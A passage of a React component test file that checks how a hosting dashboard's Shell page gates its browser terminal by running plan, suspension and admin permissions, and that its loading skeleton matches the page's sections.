    // or SSH command is drawn.
    expect(vi.mocked(useShellGate)).toHaveBeenLastCalledWith("srv-example");
    expect(instances.asked).toHaveBeenLastCalledWith("srv-example", {
      skip: true,
      poll: false,
    });
    expect(screen.queryByTestId("web-shell-terminal")).toBeNull();
    expect(screen.queryByText(/^ssh /)).toBeNull();
    expect(screen.queryByText("Shell access isn't available")).toBeNull();
    // Render's plan branch draws no header (w1/198).
    expect(screen.queryByRole("heading", { name: "Web Shell" })).toBeNull();
  });

  // w5/m928: the Shell follows the plan the instances run, as bex-api's
  // shell gate does: a paid plan saved for the next deploy changes nothing
  // until that deploy.
  it("opens the dialog while the instances run Free with a paid plan saved", async () => {
    free();
    serverState.service = {
      ...serverState.service!,
      plan: "starter",
      runningPlan: "free",
    };
    renderPage();

    expect(
      await screen.findByRole("dialog", { name: "Enable Shell Access" }),
    ).toBeInTheDocument();
    expect(screen.queryByTestId("web-shell-terminal")).toBeNull();
  });

  it("keeps the shell while the instances run a paid plan with Free saved", async () => {
    serverState.service = {
      ...serverState.service!,
      plan: "free",
      runningPlan: "starter",
    };
    renderPage();

    expect(await screen.findByTestId("web-shell-terminal")).toBeInTheDocument();
    expect(screen.queryByRole("dialog")).toBeNull();
  });

  it("opens the dialog on a suspended Free service too, as the plan comes first", async () => {
    free();
    serverState.service = { ...serverState.service!, suspended: true };
    renderPage();

    expect(
      await screen.findByRole("dialog", { name: "Enable Shell Access" }),
    ).toBeInTheDocument();
    expect(screen.queryByRole("link", { name: "Resume service" })).toBeNull();
  });

  it("names a refused caller's reason first, with no dialog", async () => {
    free();
    vi.mocked(useShellGate).mockReturnValue({
      refresh: refreshShellGate,
      gate: { kind: "denied", reasonKey: "capabilities.actionAdminOnly" },
      reason: "This action is limited to admins.",
    });
    renderPage();

    expect(await screen.findByTestId("web-shell-refused")).toHaveTextContent(
      "This action is limited to admins.",
    );
    // The sample's 300 px box, so the two still match (w1/m763).
    expect(screen.getByTestId("web-shell-refused")).toHaveAttribute(
      "data-shell-box",
      "sample",
    );
    expect(screen.queryByRole("dialog")).toBeNull();
    expect(screen.queryByTestId("shell-sample-terminal")).toBeNull();
    // Render names the permission under its header, with no command
    // (w1/198).
    expect(commandLine()).toHaveTextContent(
      /^Run commands inside your service without setting up SSH\.$/,
    );
    expect(
      commandLine().compareDocumentPosition(
        screen.getByTestId("web-shell-refused"),
      ),
    ).toBe(Node.DOCUMENT_POSITION_FOLLOWING);
  });

  it("waits for the decision before it opens the dialog", async () => {
    free();
    vi.mocked(useShellGate).mockReturnValue({
      refresh: refreshShellGate,
      gate: { kind: "checking" },
      reason: undefined,
    });
    renderPage();

    expect(
      await screen.findByTestId("shell-sample-terminal"),
    ).toBeInTheDocument();
    expect(screen.queryByRole("dialog")).toBeNull();
  });

  it("opens the dialog when the decision cannot be read", async () => {
    free();
    vi.mocked(useShellGate).mockReturnValue({
      refresh: refreshShellGate,
      gate: {
        kind: "unavailable",
        reasonKey: "capabilities.actionUnavailable",
      },
      reason: "Unavailable.",
    });
    renderPage();

    expect(
      await screen.findByRole("dialog", { name: "Enable Shell Access" }),
    ).toBeInTheDocument();
  });
});

// w4/143: a suspended paid service names its remedy, unchanged by w1/m693.
describe("service Shell page remedies (w4/143)", () => {
  it("sends a suspended paid service to Resume, with no dialog", async () => {
    serverState.service = {
      ...serverState.service!,
      sshAddress: null,
      plan: "starter",
      suspended: true,
    };
    renderPage();

    expect(
      await screen.findByText(
        "This service is suspended. Resume it to connect over SSH.",
      ),
    ).toBeInTheDocument();
    expect(
      screen.getByRole("link", { name: "Resume service" }),
    ).toHaveAttribute("href", "/services/srv-example/settings#suspend");
    expect(screen.queryByRole("dialog")).toBeNull();
    expect(screen.queryByTestId("shell-sample-terminal")).toBeNull();
  });
});

// w4/726: Render keeps a protected environment's shell to Admins, in the
// browser and over SSH, so a Developer there reads why in place of both.
describe("service Shell page in a protected environment", () => {
  it("hands the shell decision to the terminal and keeps the command from the header's line", async () => {
    vi.mocked(useShellGate).mockReturnValue({
      refresh: refreshShellGate,
      gate: { kind: "denied", reasonKey: "capabilities.actionAdminOnly" },
      reason: "This action is limited to admins.",
    });
    renderPage();

    // Render's header for a caller who may not open a shell: its sentence
    // alone, with no command and no key prompt. The reason is the panel's,
    // in the terminal's place.
    expect(
      await screen.findByText(
        "Run commands inside your service without setting up SSH.",
      ),
    ).toBeInTheDocument();
    expect(vi.mocked(useShellGate)).toHaveBeenCalledWith("srv-example");
    expect(screen.getByTestId("web-shell-terminal")).toHaveAttribute(
      "data-shell",
      "denied",
    );
    expect(screen.queryByText(/^ssh /)).not.toBeInTheDocument();
    expect(screen.queryByText(/SSH command/)).not.toBeInTheDocument();
    expect(
      screen.queryByRole("link", { name: "add an SSH public key." }),
    ).toBeNull();
  });

  it("names no command to a refused caller with no key either", async () => {
    vi.mocked(useShellGate).mockReturnValue({
      refresh: refreshShellGate,
      gate: {
        kind: "blocked",
        precondition: "suspended",
        reasonKey: "capabilities.blockedSuspended",
      },
      reason: "Resume the service first.",
    });
    keys.hasKey = false;
    renderPage();

    expect(
      await screen.findByText(
        "Run commands inside your service without setting up SSH.",
      ),
    ).toBeInTheDocument();
    expect(
      screen.queryByRole("link", { name: "add an SSH public key." }),
    ).toBeNull();
  });

  it("asks nothing for a service with no shell", async () => {
    serverState.service = { ...serverState.service!, sshAddress: null };
    renderPage();

    expect(
      await screen.findByText("Shell access isn't available"),
    ).toBeInTheDocument();
    expect(vi.mocked(useShellGate)).toHaveBeenLastCalledWith(null);
  });
});

// w27/m1141: the page and its frame draw one list of sections. The page reads
// the loaded service, the frame the service the cache holds.
describe("the Shell page and its loading frame", () => {
  const address = "srv-example@ssh.bex.co";
  it.each([
    [
      "a web service",
      { type: "web_service", sshAddress: address },
      "web-terminal",
    ],
    [
      "a private service",
      { type: "private_service", sshAddress: address },
      "web-terminal",
    ],
    [
      "a worker",
      { type: "background_worker", sshAddress: address },
      "web-terminal",
    ],
    ["a cron job", { type: "cron_job", sshAddress: null }, "web-terminal"],
    [
      "an image-backed service",
      { type: "web_service", runtime: "image", sshAddress: address },
      "web-terminal",
    ],
    [
      "a service before its first release",
      { type: "web_service", sshAddress: address, revision: "" },
      "web-terminal",
    ],
    [
      "a static site",
      { type: "static_site", plan: null, sshAddress: null },
      "ssh-connection",
    ],
    [
      "a suspended service",
      { type: "web_service", suspended: true, sshAddress: null },
      "ssh-connection",
    ],
    [
      "a Free service",
      { type: "web_service", plan: "free", sshAddress: null },
      "sample-terminal",
    ],
    [
      "a suspended Free service",
      { type: "web_service", plan: "free", suspended: true, sshAddress: null },
      "sample-terminal",
    ],
  ])("draw the same sections for %s", async (_, fields, terminal) => {
    const service = {
      ...serverState.service!,
      suspended: false,
      phase: "Running",
      ...fields,
    } as ServiceView;
    serverState.service = service;
    const page = renderPage();
    await screen.findByText(i18n.t("services.shellDescription"));
    const frame = render(
      <ServiceShellSkeleton
        access={shellAccess({
          ...service,
          suspended: service.suspended ? "suspended" : "not_suspended",
        })}
      />,
    );
    expect(expectSameSections(page.container, frame.container)).toEqual([
      "description",
      terminal,
    ]);
  });

  it("draw the same sections before the service is known", async () => {
    serverState.service = null;
    serverState.loading = true;
    const page = renderPage();
    await vi.waitFor(() =>
      expect(page.container.firstElementChild).not.toBeNull(),
    );
    const frame = render(<ServiceShellSkeleton access={null} />);
    expectSameSections(page.container, frame.container);
  });
});
